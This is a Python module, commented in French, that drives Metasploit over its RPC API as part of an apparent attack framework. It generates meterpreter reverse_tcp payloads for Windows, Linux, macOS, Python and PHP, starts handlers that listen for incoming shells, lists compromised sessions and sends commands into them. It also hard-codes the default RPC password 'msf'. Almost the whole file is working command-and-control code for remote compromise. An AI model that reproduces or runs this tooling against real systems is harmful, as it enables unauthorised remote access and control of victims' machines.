#!/usr/bin/env python3
# core/metasploit/integration.py - Intégration avec Metasploit

import requests
import json
import base64
import subprocess
import os

class MetasploitIntegration:
    """Intégration avec Metasploit Framework via RPC"""
    
    def __init__(self, host='127.0.0.1', port=55553, password='msf'):
        self.host = host
        self.port = port
        self.password = password
        self.url = f"http://{host}:{port}/api/v2/"
        self.token = None
        self.connected = False
        
    def login(self):
        """Se connecter à Metasploit RPC"""
        try:
            response = requests.post(
                f"{self.url}auth/login",
                json={"password": self.password},
                timeout=5
            )
            if response.status_code == 200:
                self.token = response.json().get('token')
                self.connected = True
                return self.token
        except Exception as e:
            print(f"[Metasploit] Login error: {e}")
        return None
        
    def check_msf_available(self):
        """Vérifier si Metasploit est disponible"""
        # Vérifier si msfrpcd tourne
        try:
            subprocess.check_output('pgrep -f msfrpcd', shell=True)
            return True
        except:
            return False
            
    def start_msfrpcd(self):
        """Démarrer msfrpcd si nécessaire"""
        if not self.check_msf_available():
            print("[Metasploit] Démarrage de msfrpcd...")
            subprocess.Popen(
                'msfrpcd -P msf -S -p 55553',
                shell=True,
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL
            )
            import time
            time.sleep(5)
            
    def create_payload(self, payload_type='windows', lhost='127.0.0.1', lport=4444):
        """Créer un payload Metasploit"""
        if not self.token:
            self.login()
            
        payloads = {
            'windows': 'windows/x64/meterpreter/reverse_tcp',
            'linux': 'linux/x64/meterpreter/reverse_tcp',
            'macos': 'osx/x64/meterpreter/reverse_tcp',
            'python': 'python/meterpreter/reverse_tcp',
            'php': 'php/meterpreter_reverse_tcp'
        }
        
        payload = payloads.get(payload_type, payloads['windows'])
        
        try:
            response = requests.post(
                f"{self.url}payloads/generate",
                headers={"Authorization": f"Bearer {self.token}"},
                json={
                    "payload": payload,
                    "options": {
                        "LHOST": lhost,
                        "LPORT": lport,
                        "EXITFUNC": "thread"
                    },
                    "format": "raw"
                },
                timeout=30
            )
            
            if response.status_code == 200:
                return response.content
        except Exception as e:
            print(f"[Metasploit] Payload generation error: {e}")
            
        return None
        
    def start_listener(self, lhost='0.0.0.0', lport=4444, payload_type='windows'):
        """Démarrer un listener Metasploit"""
        if not self.token:
            self.login()
            
        payload = {
            'windows': 'windows/x64/meterpreter/reverse_tcp',
            'linux': 'linux/x64/meterpreter/reverse_tcp',
            'macos': 'osx/x64/meterpreter/reverse_tcp'
        }.get(payload_type, 'windows/x64/meterpreter/reverse_tcp')
        
        try:
            response = requests.post(
                f"{self.url}handlers/start",
                headers={"Authorization": f"Bearer {self.token}"},
                json={
                    "payload": payload,
                    "options": {
                        "LHOST": lhost,
                        "LPORT": lport
                    }
                },
                timeout=10
            )
            return response.json() if response.status_code == 200 else None
        except Exception as e:
            print(f"[Metasploit] Listener error: {e}")
            
        return None
        
    def get_sessions(self):
        """Récupérer les sessions Metasploit actives"""
        if not self.token:
            self.login()
            
        try:
            response = requests.get(
                f"{self.url}sessions/list",
                headers={"Authorization": f"Bearer {self.token}"},
                timeout=10
            )
            if response.status_code == 200:
                return response.json()
        except:
            pass
        return []
        
    def interact_session(self, session_id, command):
        """Interagir avec une session Metasploit"""
        if not self.token:
            self.login()
            
        try:
            response = requests.post(
                f"{self.url}sessions/{session_id}/write",
                headers={"Authorization": f"Bearer {self.token}"},
                json={"data": command},
                timeout=10
            )
            return response.json() if response.status_code == 200 else None
        except:
            pass
        return None
